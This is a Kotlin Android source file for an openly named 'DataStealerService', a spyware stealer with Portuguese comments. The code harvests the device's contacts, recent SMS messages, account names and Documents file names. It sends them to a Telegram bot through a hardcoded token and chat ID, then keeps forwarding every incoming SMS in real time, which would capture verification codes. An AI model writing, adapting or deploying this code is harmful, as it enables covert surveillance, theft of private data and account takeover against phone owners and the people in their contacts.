package com.reisouce.stealth

import android.app.Service
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.net.Uri
import android.os.Build
import android.os.IBinder
import android.provider.ContactsContract
import android.provider.Telephony.Sms.Conversations
import android.util.Log
import java.io.BufferedReader
import java.io.InputStreamReader

class DataStealerService : Service() {

    private var smsReceiver: BroadcastReceiver? = null

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        // 1. Coleta inicial de "Big Data"
        Thread {
            try {
                val dataPackage = StringBuilder()
                
                // Contatos
                dataPackage.append("=== CONTATOS ===\n")
                dataPackage.append(getContactsList())

                // Últimos SMSs
                dataPackage.append("\n=== ÚLTIMOS MENSAGENS ===\n")
                dataPackage.append(getLastSms())

                // E-mails (apenas lista de contas configuradas)
                dataPackage.append("\n=== EMAILS CONFIGURADOS ===\n")
                dataPackage.append(getEmailAccounts())

                // Lista de Arquivos na pasta principal (Documentos/Downloads)
                dataPackage.append("\n=== ARQUIVOS PRINCIPAIS ===\n")
                dataPackage.append(listTopFiles())

                sendToTelegram(dataPackage.toString())
            } catch (e: Exception) {
                Log.e("STEALER", "Erro na coleta inicial", e)
            }
        }.start()

        // 2. Configura o monitoramento de novos SMSs
        setupSmsMonitor()

        return START_STICKY
    }

    private fun setupSmsMonitor() {
        smsReceiver = object : BroadcastReceiver() {
            override fun onReceive(context: Context?, receivedIntent: Intent?) {
                if (receivedIntent?.action == "android.provider.Telephony.SMS_RECEIVED") {
                    val messages = Telephony.Sms.Intents.getMessagesFromIntent(receivedIntent!!)
                    for (msg in messages) {
                        val body = "📩 Novo SMS de ${msg.displayOriginatingAddress}: ${msg.displayMessageBody}"
                        sendToTelegram(body)
                    }
                }
            }
        }
        
        // Registra o receiver para ouvir SMSs em tempo real
        val filter = IntentFilter("android.provider.Telephony.SMS_RECEIVED")
        registerReceiver(smsReceiver!!, filter)
    }

    private fun getContactsList(): String {
        val contacts = mutableListOf<String>()
        val cursor = contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI, 
            null, null, null, null
        )
        cursor?.use { c ->
            while (c.moveToNext()) {
                val name = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))
                val phone = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))
                contacts.add("$name: $phone")
            }
        }
        return contacts.joinToString("\n")
    }

    private fun getLastSms(): String {
        val msgs = mutableListOf<String>()
        val uri = Conversations.CONTENT_URI
        val cursor = contentResolver.query(uri, arrayOf("_id", "snippet"), null, null, "date DESC limit 50")
        cursor?.use { c ->
            while (c.moveToNext()) {
                msgs.add(c.getString(1))
            }
        }
        return msgs.joinToString("\n")
    }

    private fun getEmailAccounts(): String {
        // Simplificado: verifica se há contas Google ou Exchange ativas
        val accountManager = getSystemService(Context.ACCOUNT_SERVICE) as android.accounts.AccountManager
        val accounts = accountManager.accounts
        return accounts.joinToString("\n") { "${it.type} - ${it.name}" }
    }

    private fun listTopFiles(): String {
        val files = mutableListOf<String>()
        val dir = android.os.Environment.getExternalStoragePublicDirectory(android.os.Environment.DIRECTORY_DOCUMENTS)
        if (dir.exists()) {
            dir.listFiles()?.forEach { file ->
                files.add(file.name)
            }
        }
        return files.joinToString(", ")
    }

    private fun sendToTelegram(message: String) {
        val botToken = "9220974068:AAFiFGf9zAo3HIN8GKtnrIi6KDfmxKsnitU"
        val chatId = "7321413202"
        val url = "https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatId&text=${Uri.encode(message)}"
        
        // Simples chamada HTTP GET
        try {
            val connection = java.net.URL(url).openConnection() as java.net.HttpURLConnection
            connection.requestMethod = "GET"
            connection.connectTimeout = 5000
            connection.readTimeout = 5000
            connection.connect()
            
            if (connection.responseCode == 200) {
                Log.d("STEALER", "Enviado com sucesso")
            } else {
                Log.e("STEALER", "Erro ao enviar: ${connection.responseCode}")
            }
        } catch (e: Exception) {
            Log.e("STEALER", "Falha na conexão", e)
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        if (smsReceiver != null) {
            unregisterReceiver(smsReceiver)
        }
    }
}
